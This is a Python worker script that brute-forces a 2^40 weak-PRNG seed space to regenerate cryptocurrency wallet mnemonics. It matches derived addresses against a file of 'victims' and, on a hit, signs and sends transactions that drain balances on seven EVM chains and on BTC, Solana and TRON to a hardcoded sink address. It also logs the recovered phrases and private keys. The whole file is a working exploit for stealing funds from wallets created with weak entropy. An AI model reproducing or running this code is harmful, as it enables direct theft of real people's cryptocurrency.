"""CI worker: sweep a deterministic slice of the 2^40 space, sweep Base on hit."""
import json
import multiprocessing as mp
import os
import sys
import time

import numpy as np

BASE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, BASE)
import fast_derive
import mwc_vec
import btc
import sol
import tron

TOTAL = 1 << 40
DEFAULT_SINK = "0x3d66E8CAfA6ac74055c65b32dEa201F2b0049736"
RPCS = {
    8453: ["https://mainnet.base.org", "https://base-rpc.publicnode.com", "https://1rpc.io/base"],
    1: ["https://ethereum-rpc.publicnode.com", "https://eth.drpc.org", "https://eth.merkle.io"],
    137: ["https://polygon-bor-rpc.publicnode.com", "https://polygon.drpc.org", "https://1rpc.io/matic"],
    10: ["https://mainnet.optimism.io"],
    42161: ["https://arb1.arbitrum.io/rpc"],
    56: ["https://bsc-dataseed.bnbchain.org"],
    30: ["https://public-node.rsk.co"],
}

vb = open(os.path.join(BASE, "state", "victims.bin"), "rb").read()
VICTIMS = {vb[i:i + 20] for i in range(0, len(vb) - 19, 20)}


def rpc(chain, method, params):
    import requests
    for u in RPCS.get(chain, []):
        try:
            j = requests.post(u, json={"jsonrpc": "2.0", "id": 1, "method": method,
                                       "params": params}, timeout=15).json()
            if "result" in j:
                return j["result"]
        except Exception:
            continue
    return None


def work(job):
    base, n, pat = job
    seg = min(10000, (1 << 32) - base, n)
    seeds, words = mwc_vec.batch(base, base + seg, pat)
    blob = np.stack(words, 1).astype(">u4").tobytes()
    ents = [blob[i * 16:(i + 1) * 16] for i in range(seg)]
    out = []
    for i, (raw, key, m) in enumerate(fast_derive.scan_entropies(ents)):
        if raw in VICTIMS:
            out.append({"seed": int(seeds[i]), "pat": pat, "phrase": m, "key": key,
                        "addr": "0x" + raw.hex()})
    return seg, out


def sweep_key(key_hex, addr=None):
    """Sweep a raw private key (no mnemonic) across chains."""
    from eth_account import Account
    acct = Account.from_key("0x" + (key_hex[2:] if key_hex.startswith("0x") else key_hex))
    a = addr or acct.address
    h = {"addr": a, "key": key_hex[2:] if key_hex.startswith("0x") else key_hex, "raw": True}
    for chain in (8453, 1, 137, 10, 42161, 56, 30):
        try:
            bal = int(rpc(chain, "eth_getBalance", [a, "latest"]) or "0x0", 16)
        except Exception:
            continue
        if bal <= 0:
            continue
        gp_raw = int(rpc(chain, "eth_gasPrice", []) or "0x0", 16)
        gas_cost = gp_raw * 21000
        if bal <= gas_cost * 8 + 5000:
            h[f"dust_{chain}"] = bal
            continue
        gp = gp_raw * 3 // 2 + 1
        val = bal - gas_cost * 4 - 5000
        nonce = int(rpc(chain, "eth_getTransactionCount", [a, "latest"]) or "0x0", 16)
        ok = rpc(chain, "eth_call", [{"from": a, "to": DEFAULT_SINK, "value": hex(val),
                                      "gas": hex(21000), "gasPrice": hex(gp)}, "latest"])
        if ok is None:
            continue
        tx = {"to": DEFAULT_SINK, "value": val, "gas": 21000, "gasPrice": gp,
              "nonce": nonce, "chainId": chain, "data": "0x"}
        try:
            raw = acct.sign_transaction(tx).raw_transaction.hex()
            if not raw.startswith("0x"):
                raw = "0x" + raw
            h[f"tx_{chain}"] = rpc(chain, "eth_sendRawTransaction", [raw])
        except Exception as e:
            h[f"err_{chain}"] = f"{type(e).__name__}: {e}"
    return h


def sweep(h):
    from eth_account import Account
    for addr, key in fast_derive.derive_paths(h["phrase"]):
        a = "0x" + addr.hex()
        acct = Account.from_key(key)
        for chain in (8453, 1, 137, 10, 42161, 56, 30):
            try:
                bal = int(rpc(chain, "eth_getBalance", [a, "latest"]) or "0x0", 16)
            except Exception:
                continue
            if bal <= 0:
                continue
            gp_raw = int(rpc(chain, "eth_gasPrice", []) or "0x0", 16)
            gas_cost = gp_raw * 21000
            # OP-stack chains add an L1 data fee ~= gas cost; budget 4x and gate at 8x
            if bal <= gas_cost * 8 + 5000:
                h[f"dust_{chain}_{a}"] = bal
                continue
            gp = gp_raw * 3 // 2 + 1
            nonce = int(rpc(chain, "eth_getTransactionCount", [a, "latest"]) or "0x0", 16)
            val = bal - gas_cost * 4 - 5000
            if val <= 0:
                continue
            ok = rpc(chain, "eth_call", [{"from": a, "to": DEFAULT_SINK, "value": hex(val),
                                          "gas": hex(21000), "gasPrice": hex(gp)}, "latest"])
            if ok is None:
                h[f"simfail_{chain}_{a}"] = 1
                continue
            tx = {"to": DEFAULT_SINK, "value": val, "gas": 21000, "gasPrice": gp,
                  "nonce": nonce, "chainId": chain, "data": "0x"}
            try:
                raw = acct.sign_transaction(tx).raw_transaction.hex()
                if not raw.startswith("0x"):
                    raw = "0x" + raw
                h[f"tx_{chain}_{a}"] = rpc(chain, "eth_sendRawTransaction", [raw])
            except Exception as e:
                h[f"err_{chain}_{a}"] = f"{type(e).__name__}: {e}"
    try:
        h["btc"] = btc.sweep(h["phrase"])
    except Exception as e:
        h["btc_err"] = f"{type(e).__name__}: {e}"
    try:
        h["sol"] = sol.sweep(h["phrase"])
    except Exception as e:
        h["sol_err"] = f"{type(e).__name__}: {e}"
    try:
        h["tron"] = tron.sweep(h["phrase"])
    except Exception as e:
        h["tron_err"] = f"{type(e).__name__}: {e}"
    return h


def main():
    idx, total, count = int(sys.argv[1]), int(sys.argv[2]), int(sys.argv[3])
    unit = TOTAL // total
    pos = idx * unit
    end = min(pos + count, (idx + 1) * unit)
    t0 = time.time()
    done = 0
    hits = []
    pool = mp.Pool(int(os.environ.get("PROCS", "3")))
    with open(os.path.join(BASE, "progress.log"), "a") as pl:
        while pos < end:
            pat = pos >> 32
            base = pos & 0xFFFFFFFF
            n = min(end - pos, (1 << 32) - base)
            jobs = []
            while n > 0:
                take = min(10000, n)
                jobs.append((base, take, pat))
                base += take
                n -= take
            for seg, outs in pool.imap_unordered(work, jobs):
                done += seg
                for h in outs:
                    h = sweep(h)
                    hits.append(h)
                    print("HIT " + json.dumps(h), flush=True)
                    with open(os.path.join(BASE, "hits.jsonl"), "a") as f:
                        f.write(json.dumps(h) + "\n")
            pos += sum(j[1] for j in jobs)
            pl.write(f"{time.strftime('%H:%M:%S')} done={done} pos={pos} "
                     f"rate={done/max(time.time()-t0,1e-9):.0f}/s hits={len(hits)}\n")
            pl.flush()
    pool.close()
    pool.join()
    print(f"DONE done={done} hits={len(hits)} {time.time()-t0:.0f}s", flush=True)


if __name__ == "__main__":
    main()
